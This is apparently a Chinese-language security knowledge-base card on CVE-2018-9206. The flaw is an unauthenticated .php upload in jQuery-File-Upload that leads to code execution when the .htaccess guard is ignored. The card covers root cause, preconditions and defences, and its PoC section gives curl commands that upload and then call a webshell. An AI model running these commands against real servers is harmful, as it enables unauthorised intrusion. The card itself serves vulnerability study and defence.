---
id: web-generic-file-upload-jquery-file-upload-htaccess-guard-invalid-unauth-upload
title: jQuery-File-Upload 未授权任意文件上传（CVE-2018-9206）：脚本执行防护依赖 .htaccess，Apache AllowOverride 关闭或 Nginx 下失效即 RCE
type: scenario
domain: web
path: web/generic/file-upload
technique: jquery-file-upload-unauth-upload-htaccess-guard-invalid
tags:
- file-upload
- jquery
- cve-2018-9206
- htaccess
- apache
- nginx
- unauthorized
- webshell
- rce
cve:
- CVE-2018-9206
affected_versions: jQuery-File-Upload < 9.22.0（原文标注：.htaccess 防护文件存在于 9.22.0 之前，其后版本改为在代码中校验上传类型）
severity: critical
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1376
  verified_at: '2026-12-18T19:25:51+08:00'
  notes: 已对照原文核对：原文明确 .htaccess（SetHandler default-handler/ForceType application/octet-stream/Content-Disposition/图片 FilesMatch 例外）存在于 9.22.0 之前、其后版本改为校验上传类型；Apache 2.3.9 起默认不读 .htaccess（未开 AllowOverride 失效）、Nginx 下完全无效；上传 .php 即 RCE，与原文一致；affected_versions 依原文标注 9.22.0 之前。PoC 中 files[]/server/php/files 为组件默认示例结构（原文提及 server/php/index.php），属合理补全；无比赛名，domain与path一致。
url: /docs/web/generic/file-upload/web-generic-file-upload-jquery-file-upload-htaccess-guard-invalid-unauth-upload/
draft: false
kb_aliases:
- CVE-2018-9206
- jQuery File Upload 任意文件上传
- jQuery-File-Upload 未授权上传
- jQuery-File-Upload .htaccess 失效
- blueimp 未授权上传
---

## 一句话结论

jQuery-File-Upload 9.22.0 之前的 PHP 上传端不做认证也不校验上传类型，其"上传目录不执行脚本"的防护完全依赖上传目录下的 Apache `.htaccess`（`SetHandler default-handler` + `ForceType application/octet-stream`）；当 Apache 未启用 AllowOverride（2.3.9 起默认不读取 .htaccess）或 Web 容器是 Nginx 时该防护完全失效，攻击者可上传 `.php` 到 Web 可访问的上传目录并直接执行，形成未授权任意文件上传 RCE（CVE-2018-9206）。

## 原理

- jQuery-File-Upload 的 PHP 上传端（默认示例 `server/php/`）在 9.22.0 之前没有扩展名/类型校验、也没有认证；作者把"禁止执行脚本"交给上传目录里的一份 `.htaccess`：
  - `SetHandler default-handler`、`ForceType application/octet-stream`、`Header set Content-Disposition attachment` 让目录内文件按静态下载处理而不执行；
  - 仅对 `gif|jpe?g|png` 用 `<FilesMatch>` 恢复 `ForceType none` 并去掉 Content-Disposition，让图片正常显示。
- 该防护成立的前提是 Web 服务器确实解析 `.htaccess`：原文指出 Apache 2.3.9 之后默认不再读取 .htaccess（未被显式开启 AllowOverride 时无效）；若使用 Nginx 等其他 Web 容器，`.htaccess` 完全不会生效。
- 因此只要上述前提不满足，上传的 `.php` 会落到 Web 目录并被 PHP 正常解析，攻击者获得任意代码执行（Web 进程权限）。
- 9.22.0 起 jQuery-File-Upload 改为在代码里检查上传文件类型——漏洞的根源是"组件把安全边界完全委托给 Web 服务器配置"。

## 触发条件

- 目标暴露 jQuery-File-Upload 的 PHP 上传端（默认示例结构 `server/php/index.php`，或应用集成的等价上传路由），且可未授权访问。
- 组件版本 < 9.22.0（原文：上述 .htaccess 存在于 9.22.0 之前，后续版本才校验上传类型）。
- Web 服务器不应用 `.htaccess`：Apache 未开启 AllowOverride（2.3.9 起默认不读 .htaccess），或容器为 Nginx 等不支持 .htaccess 的服务器。
- 上传目录位于 Web 可访问路径，且该目录下 PHP 可被解析执行。

## 利用步骤

1. 识别站点是否使用 jQuery-File-Upload：页面/JS 中引用 `jquery.fileupload.js` 等文件，或直接访问其默认上传端（仓库自带示例为 `/server/php/index.php`）。
2. 用 multipart 直接 POST 一个 `.php` 文件（jQuery-File-Upload 默认表单字段为 `files[]`，附件的 filename 保留 `.php` 后缀）。
3. 从响应 JSON 的 `files[0].url` 取得落地路径（若响应未回显可按默认上传目录拼接）。
4. 请求该 URL：在 .htaccess 不生效的环境下 PHP 被解析，webshell 执行。

## PoC

```bash
# 未授权上传 .php（不带任何认证头）
curl -s -F "files[]=@shell.php;filename=shell.php" http://target/server/php/index.php
# 响应形如：{"files":[{"name":"shell.php","size":...,"url":"http://target/server/php/files/shell.php",...}]}
curl http://target/server/php/files/shell.php
```

## 变体与关联

- 同一上传入口在服务端用 ImageMagick/Ghostscript 处理图片时，可上传伪装成 png/gif/jpg 的 PostScript 触发 ImageTragick（CVE-2016-3714）类的 `%pipe%` 命令执行，见库内 file-upload 下"上传伪装图片/PDF 触发 Ghostscript/ImageMagick 管道执行"卡。
- 同一组件默认上传端还存在未授权列出全部已上传文件并按 `?file=` 删除文件的 IDOR 问题，见 web/generic/auth 下对应卡。
- 更一般的"上传目录 .htaccess 被藐视/缺失 → webshell 落地"贯穿同类 PHP 上传组件，判断关键是上传后脚本能否执行，而不是组件有没有写 .htaccess。

## 检测与防御

- 升级 jQuery-File-Upload 到 9.22.0 以上，并在上传接口前加认证/访问控制。
- 不依赖 .htaccess：在 Web 服务器配置层禁止上传目录执行脚本（Apache 目录级 `php_flag engine off` / 移除 PHP handler，Nginx 用 location 禁止上传目录的 PHP 解析）。
- 检查 AllowOverride 是否真正开启（Apache 2.3.9+ 默认不读 .htaccess）；迁移到 Nginx 等容器后要重新验证上传目录行为。
- 安全评估：访问站点 JS 依赖中的 jquery.fileupload 组件并探测 `server/php` 等默认上传端；上传无害的 .php 探针，确认是否被解析。
